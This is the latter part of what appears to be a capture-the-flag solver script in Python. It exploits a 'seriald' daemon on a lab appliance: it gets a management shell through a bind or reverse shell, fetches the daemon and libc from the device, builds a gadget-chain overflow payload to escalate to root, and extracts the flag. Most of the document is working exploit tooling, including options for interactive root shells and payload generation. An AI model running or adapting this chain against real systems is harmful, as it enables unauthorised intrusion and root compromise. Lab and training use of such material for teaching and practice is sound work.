        DISCOVERED = gadgets.discover(libc_path)
        PICKS = gadgets.select(DISCOVERED)
    except gadgets.ChainError as exc:
        fail("could not derive the gadgets from the C library: %s" % exc)
    for role, gadget in PICKS.items():
        log_info("libc: %-9s gadget at %#x (sp advance %d)",
                 role, gadget.addr, gadget.advance)
    log_info("gadget offsets resolved for the appliance's C library")


def find_seriald():
    """
    Locate the daemon binary on this machine.

    Only used by the organizer's local tests; the solver itself fetches
    the binary off the appliance.
    """
    here = os.path.dirname(os.path.abspath(__file__))
    candidates = [
        "/usr/sbin/seriald",
        os.path.join(here, "..", "build", "services", "seriald", "seriald"),
        os.path.join(os.getcwd(), "build", "services", "seriald", "seriald"),
    ]
    for c in candidates:
        if os.path.isfile(c):
            return os.path.abspath(c)
    return None


# ---------------------------------------------------------------------------

def extract_flag(text):
    """
    Pull the flag out of the shell output.

    The deployment decides the format, so this does not assume a prefix.
    It looks for a brace-delimited token first, then for a bare token on
    a line that is labelled as the flag.
    """
    # A brace-delimited token, with or without a prefix. The prefix may
    # contain letters, digits, underscores and hyphens.
    for m in re.finditer(r"[A-Za-z0-9_-]{0,32}\{[^{}\n]{1,200}\}", text):
        return m.group(0)

    # A labelled line, e.g. "FLAG=..." or "flag: ...".
    for m in re.finditer(r"(?im)^\s*flag\s*[:=]\s*(\S+)\s*$", text):
        return m.group(1)

    # A bare token on its own line.
    for line in text.splitlines():
        line = line.strip()
        if re.fullmatch(r"[A-Za-z0-9_-]{8,128}", line):
            return line
    return None


def build_parser():
    ap = argparse.ArgumentParser(
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter)

    sub = ap.add_subparsers(dest="cmd")

    def common(p):
        p.add_argument("--url", default="http://192.168.1.196:8080",
                       help="base URL of the appliance web interface")
        p.add_argument("--user", default=USER,
                       help="web interface user")
        p.add_argument("--password", default=PASSWORD,
                       help="web interface password")
        p.add_argument("--host-addr", default=None,
                       help="address the appliance dials to reach the "
                            "participant (its view of our host). "
                            "Auto-detected when not given.")
        p.add_argument("--revsh-port", type=int, default=REVSH_PORT,
                       help="port for the stage-1 reverse shell (legacy)")
        p.add_argument("--bridge-port", type=int, default=BRIDGE_PORT,
                       help="port for the stage-2 bridge (legacy)")
        p.add_argument("--bridge-bind", default="0.0.0.0",
                       help="address the bridge listener binds to (legacy)")
        p.add_argument("--shell-host", default=None,
                       help="host to reach the appliance bind shell on "
                            "(default: the --url host)")
        p.add_argument("--shell-port", type=int, default=SHELL_PORT,
                       help="port of the stage-1 bind shell (forwarded out "
                            "of the guest)")
        p.add_argument("--work", default="build/solve",
                       help="scratch directory for the fetched binaries")
        p.add_argument("--timeout", type=float, default=20,
                       help="seconds to wait for a command's output")
        p.add_argument("--stage1-timeout", type=float, default=60,
                       help="seconds to wait for the appliance to connect back")
        p.add_argument("-v", "--verbose", action="count", default=0,
                       help="say more: -v for what is being attempted, "
                            "-vv for the raw detail")
        p.add_argument("-q", "--quiet", action="store_true",
                       help="only report the results")
        return p

    def exploit_opts(p):
        p.add_argument("--client-fd", type=int, default=6,
                       help="descriptor the daemon gave the control "
                            "connection (6 for the first client)")
        p.add_argument("--command", default=None,
                       help="command the chain runs instead of the "
                            "interactive-shell redirection")
        p.add_argument("--buf-tx-margin", type=lambda s: int(s, 0),
                       default=0x100,
                       help="how much buf_tx exceeds the payload length")
        p.add_argument("--config-path", default="/data/seriald/port.cfg",
                       help="path of the daemon's configuration on disk")
        p.add_argument("--control-socket", default="/run/seriald/control.sock",
                       help="path of the daemon's control socket")
        p.add_argument("--bridge-script", default="/tmp/bridge.sh",
                       help="path of the bridge script on the appliance")
        p.add_argument("--daemon-path", default="/usr/sbin/seriald",
                       help="path of the daemon binary on the appliance")
        p.add_argument("--libc-path", action="append", default=None,
                       help="path of the C library on the appliance; may be "
                            "given more than once")
        p.add_argument("--payload-out", default=None,
                       help="write the payload here as well")
        p.add_argument("--no-fetch", action="store_true",
                       help="do not fetch the binaries; use the ones already "
                            "in the work directory")
        return p

    # The default action: both stages, print the flag.
    p = common(exploit_opts(sub.add_parser(
        "solve", help="run both stages and print the flag (default)")))
    p.add_argument("-i", "--interactive", action="store_true",
                   help="drop into an interactive root shell after the "
                        "overflow lands")
    p.add_argument("--stage", choices=("both", "stage1", "stage2"),
                   default="both",
                   help="stop after a stage (default: both)")

    p = common(sub.add_parser(
        "stage1", help="only get a management shell"))
    p.add_argument("-i", "--interactive", action="store_true",
                   help="drop into an interactive management shell")

    p = common(exploit_opts(sub.add_parser(
        "stage2", help="only run the overflow stage"))
    )
    p.add_argument("-i", "--interactive", action="store_true",
                   help="drop into an interactive root shell")
    p.add_argument("--libc-base", type=lambda s: int(s, 0), default=None,
                   help="skip the probe and use this C library base")

    p = common(sub.add_parser(
        "payload", help="build the payload and write it out"))
    p.add_argument("--libc-base", type=lambda s: int(s, 0), default=None,
                   help="C library base to build for")
    p.add_argument("--out", required=True,
                   help="file to write the payload to")

    return ap


def config_from_args(args):
    cfg = Config()
    cfg.url = args.url.rstrip("/")
    cfg.user = args.user
    cfg.password = args.password
    # The command line wins. Otherwise the address is left unset and the
    # appliance reads it off its own filesystem, so the same solver works
    # against a local launcher and against a containerised one.
    if args.host_addr:
        cfg.host_addr = args.host_addr
        cfg.host_addr_source = "the command line"
    else:
        cfg.host_addr = None
        cfg.host_addr_source = "/run/lab_host_addr on the appliance"
    cfg.revsh_port = args.revsh_port
    cfg.bridge_port = args.bridge_port
    cfg.bridge_bind = args.bridge_bind
    cfg.shell_port = args.shell_port
    cfg.shell_host = args.shell_host or urllib.parse.urlparse(cfg.url).hostname
    cfg.work = os.path.abspath(args.work)
    cfg.timeout = args.timeout
    cfg.stage1_timeout = args.stage1_timeout
    cfg.interactive = getattr(args, "interactive", False)
    cfg.stage = getattr(args, "stage", "both")

    if hasattr(args, "client_fd"):
        cfg.client_fd = args.client_fd
        cfg.command = args.command
        cfg.buf_tx_margin = args.buf_tx_margin
        cfg.config_path = args.config_path
        cfg.control_socket = args.control_socket
        cfg.bridge_script = args.bridge_script
        cfg.daemon_path = args.daemon_path
        if args.libc_path:
            cfg.libc_paths = tuple(args.libc_path)
        cfg.payload_path = args.payload_out
        cfg.fetch = not args.no_fetch
    return cfg


def cmd_stage1(cfg):
    """Get a management shell, report what it is, optionally hand it over."""
    log_verbose("stage 1: starting")
    shell_conn = stage1(cfg)
    shell = Shell(shell_conn)
    shell.read(timeout=10)
    ident = shell.run("id")
    if b"uid=1000" not in ident:
        log_info("stage 1: the shell is not the management account (%r)"
                 % ident[:120])
    else:
        log_info("stage 1: shell as the management account")

    if cfg.interactive:
        log_info("stage 1: interactive management shell (Ctrl-D to leave)")
        shell.interactive()
    return shell


def cmd_stage2(shell, cfg, libc_base=None):
    """Escalate to root over the control socket."""
    log_verbose("stage 2: starting")
    # The two binaries the chain is built from are fetched straight off
    # the appliance, over the same shell. Nothing has to be shipped
    # alongside this script. With --no-fetch the copies already in the
    # work directory are used instead.
    seriald_path = os.path.join(cfg.work, "seriald")
    libc_path = os.path.join(cfg.work, "libc.so.6")
    if cfg.fetch:
        seriald_path, libc_path = fetch_toolchain(shell, cfg.work, cfg)
    elif not (os.path.isfile(seriald_path) and os.path.isfile(libc_path)):
        fail("--no-fetch was given but %s has no seriald and libc.so.6"
             % cfg.work)
    else:
        log_info("using the binaries already in %s" % cfg.work)
    resolve_binary(seriald_path, libc_path)

    if libc_base is None:
        libc_base = guest_libc_base(shell, cfg)
        if libc_base is None:
            fail("could not determine the C library base on the appliance")
    log_info("stage 2: C library base is %#x" % libc_base)

    command = cfg.command or ROOT_EXFIL_CMD
    payload = build_payload(libc_base, client_fd=cfg.client_fd,
                            command=command)
    log_info("stage 2: payload is %d bytes" % len(payload))

    if cfg.payload_path:
        with open(cfg.payload_path, "wb") as fh:
            fh.write(payload)
        log_info("stage 2: payload written to %s" % cfg.payload_path)

    stage2_prep(shell, payload, cfg)

    # The root finale dropped the flag at a world-readable path; read it back
    # over the management shell. The daemon is supervised and may be
    # mid-restart right after the overflow, so a few attempts are made.
    text = ""
    flag = None
    for _ in range(4):
        out = shell.run("cat %s 2>/dev/null; echo ---END---; id"
                        % ROOT_EXFIL_PATH, timeout=20)
        text = out.decode(errors="replace")
        flag = extract_flag(text.split("---END---")[0])
        if flag:
            break
        time.sleep(2.0)
    print(text)

    if flag:
        log_success("root flag: %s", flag)
        return 0, text

    if cfg.interactive:
        log_info("stage 2: interactive management shell (Ctrl-D to leave)")
        shell.interactive()
    return 1, text


def cmd_payload(cfg, args):
    """Build a payload without touching the appliance."""
    work = cfg.work
    seriald_path = os.path.join(work, "seriald")
    libc_path = os.path.join(work, "libc.so.6")
    log_verbose("payload: looking for the binaries in %s", work)
    if not (os.path.isfile(seriald_path) and os.path.isfile(libc_path)):
        fail("no binaries in %s - run 'solve' first to fetch them" % work)
    resolve_binary(seriald_path, libc_path)

    base = args.libc_base
    if base is None:
        fail("--libc-base is required to build a payload offline")
    payload = build_payload(base, client_fd=cfg.client_fd,
                            command=cfg.command)
    with open(args.out, "wb") as fh:
        fh.write(payload)
    log_info("payload is %d bytes, written to %s" % (len(payload), args.out))
    return 0


def main():
    ap = build_parser()
    args = ap.parse_args()

    # The verbosity level is a global, because the log helpers are called
    # from deep inside the stage functions.
    set_verbosity(args.verbose, quiet=args.quiet)

    cmd = args.cmd or "solve"
    if cmd == "payload":
        cfg = config_from_args(args)
        return cmd_payload(cfg, args)

    cfg = config_from_args(args)
    log_info("configuration: %s" % cfg.describe())
    log_verbose("verbosity: %d", VERBOSITY)

    if cmd == "stage1":
        cmd_stage1(cfg)
        return 0

    if cmd == "stage2":
        # Stage 2 alone still needs a management shell, so stage 1 runs
        # to obtain one; only the escalation is skipped.
        shell = cmd_stage1(cfg)
        rc, _ = cmd_stage2(shell, cfg, libc_base=args.libc_base)
        return rc

    # solve: both stages.
    shell = cmd_stage1(cfg)
    if cfg.stage == "stage1":
        return 0
    rc, _ = cmd_stage2(shell, cfg)
    return rc


if __name__ == "__main__":
    sys.exit(main())
